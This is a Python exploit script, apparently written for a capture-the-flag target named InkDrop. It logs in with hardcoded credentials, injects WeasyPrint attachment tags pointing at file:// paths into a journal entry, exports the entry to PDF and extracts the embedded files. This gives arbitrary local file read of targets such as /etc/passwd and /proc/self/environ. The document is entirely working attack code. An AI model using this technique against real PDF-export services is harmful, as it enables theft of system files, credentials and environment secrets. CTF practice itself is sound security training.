#!/usr/bin/env python3
"""WeasyPrint attachment-LFI reader for InkDrop (Argentina CTF).
Creates a journal entry whose content embeds local files via
<link rel="attachment" href="file://PATH">, exports it to PDF, and extracts
every embedded file. Arbitrary local file read as the `inkdrop` service user.

Usage: lfi.py /etc/passwd /proc/self/environ /opt/inkdrop/app.py ...
"""
import sys, os, json, subprocess, zlib, re, tempfile
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import importlib.util
spec = importlib.util.spec_from_file_location("mfetch", os.path.join(os.path.dirname(os.path.abspath(__file__)), "mfetch.py"))
mf = importlib.util.module_from_spec(spec); spec.loader.exec_module(mf)

H = "app.journal.secdojo"
UA = "InkDrop-Android/2.8.3 (com.inkdrop.journal; build:283; Android 14)"
EMAIL, PW = "mob_d@farce.dojo", "MobPass123!"

def login():
    head, body = mf.http("POST", "/api/v1/login", H,
                         {"User-Agent": UA, "Content-Type": "application/json"},
                         json.dumps({"email": EMAIL, "password": PW}))
    return json.loads(body)["access_token"]

def read_files(paths, tok):
    links = "".join(f'<link rel="attachment" href="file://{p}">' for p in paths)
    head, body = mf.http("POST", "/api/v1/entries", H,
                         {"Authorization": "Bearer " + tok, "Content-Type": "application/json"},
                         json.dumps({"title": "x", "content": "<h1>x</h1>" + links}))
    eid = json.loads(body)["entry"]["_id"]
    head, pdf = mf.http("GET", f"/api/v1/entries/{eid}/export", H,
                        {"Authorization": "Bearer " + tok})
    tmp = tempfile.mktemp(suffix=".pdf"); open(tmp, "wb").write(pdf)
    # list names in order
    try:
        listing = subprocess.run(["pdfdetach", "-list", tmp], capture_output=True, text=True).stdout
    except FileNotFoundError:
        listing = ""
    outdir = tempfile.mkdtemp()
    subprocess.run(["pdfdetach", "-saveall", "-o", outdir, tmp], capture_output=True)
    results = {}
    for fn in os.listdir(outdir):
        results[fn] = open(os.path.join(outdir, fn), "rb").read()
    return results, listing

if __name__ == "__main__":
    paths = sys.argv[1:] or ["/etc/passwd"]
    tok = login()
    results, listing = read_files(paths, tok)
    for name, data in results.items():
        print(f"\n===== {name} ({len(data)} bytes) =====")
        try:
            sys.stdout.write(data.decode("utf-8", "replace"))
        except Exception:
            sys.stdout.buffer.write(data)
        print()
